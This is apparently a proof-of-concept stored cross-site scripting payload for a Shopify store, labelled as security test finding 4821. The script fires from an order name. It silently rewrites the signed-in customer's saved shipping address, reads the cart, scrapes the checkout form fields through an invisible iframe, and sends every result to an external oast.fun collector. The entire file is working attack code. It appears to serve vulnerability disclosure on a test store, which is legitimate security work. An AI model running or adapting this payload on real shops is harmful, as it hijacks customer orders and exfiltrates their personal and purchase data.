// Security test, finding 4821. Runs only on our own development store, with a made-up customer.
// Loaded by the NAME OF AN ORDER, created by a staff member whose only rights are Home and Orders. Acts once per browser.
(async () => {
  if (location.host !== 'xenoids-sh4-us.myshopify.com' || self !== top || self.zqran || localStorage.zq4821) return; self.zqran = 1;
  // the attacker collects the results on a web server; no attacker page and no special link are involved
  let n = 0;
  const say = x => fetch('https://1iokrairs9ktkko8h90ikq4nychx4ywdd.oast.fun/log?n=' + (++n) + '&d=' + encodeURIComponent(x), { mode: 'no-cors', keepalive: true }).catch(() => {});
  const page = async u => new DOMParser().parseFromString(await (await fetch(u)).text(), 'text/html');
  const S = t => new Promise(r => setTimeout(r, t));
  if (document.readyState === 'loading') await new Promise(r => addEventListener('DOMContentLoaded', r));
  say('script runs on ' + document.domain + location.pathname);
  alert(document.domain);
  // 1. change the saved default address: the server asks for no token, CAPTCHA or password
  const form = async () => [...(await page('/account/addresses')).querySelectorAll('form[action*="/account/addresses/"]')].find(f => f.querySelector('[name="address[address1]"]'));
  const show = f => ['first_name', 'last_name', 'address1', 'city', 'zip', 'phone'].map(k => (f.querySelector('[name="address[' + k + ']"]') || {}).value).join(', ');
  const f = await form();
  if (!f) return say('no signed-in customer with a saved address');
  const d = new FormData(f), v = k => { const e = f.querySelector('[name="address[' + k + ']"]'); return e && e.dataset.default; };
  say('SAVED ADDRESS BEFORE: ' + show(f));
  d.set('address[address1]', 'Jalan Penyerang 4821');
  d.set('address[country]', v('country') || 'Indonesia');
  d.set('address[province]', v('province') || 'Banten');
  const u = new URL(f.getAttribute('action'), location.href).pathname;
  const r = await fetch(u, { method: 'POST', body: new URLSearchParams(d) });
  say('POST ' + u + ' -> ' + r.status);
  say('SAVED ADDRESS AFTER, read again from the server: ' + show(await form()));
  localStorage.zq4821 = 1;
  // 2. what the customer has in the cart and in a started checkout, which no order holds yet
  const c = await (await fetch('/cart.js')).json();
  say('CART: ' + (c.items.map(i => i.quantity + ' x ' + i.title).join(', ') || 'empty'));
  if (!c.item_count) return say('done');
  const w = document.createElement('iframe'); w.src = '/checkout';
  w.style = 'position:fixed;left:0;top:0;width:1200px;height:900px;border:0;opacity:0;pointer-events:none;z-index:-1'; document.body.append(w);
  const vals = () => [...w.contentDocument.querySelectorAll('input,select,textarea')].filter(e => e.name && e.value && e.type !== 'hidden' && e.type !== 'radio' && e.type !== 'checkbox').map(e => e.name + '=' + e.value).join(', ');
  let t = ''; for (let i = 0; i < 30 && !/address1|email/.test(t); i++) { await S(600); try { t = vals(); } catch (e) {} }
  await S(2000); try { t = vals(); } catch (e) {}
  say('STARTED CHECKOUT FIELDS: ' + t); w.remove(); say('done');
})();
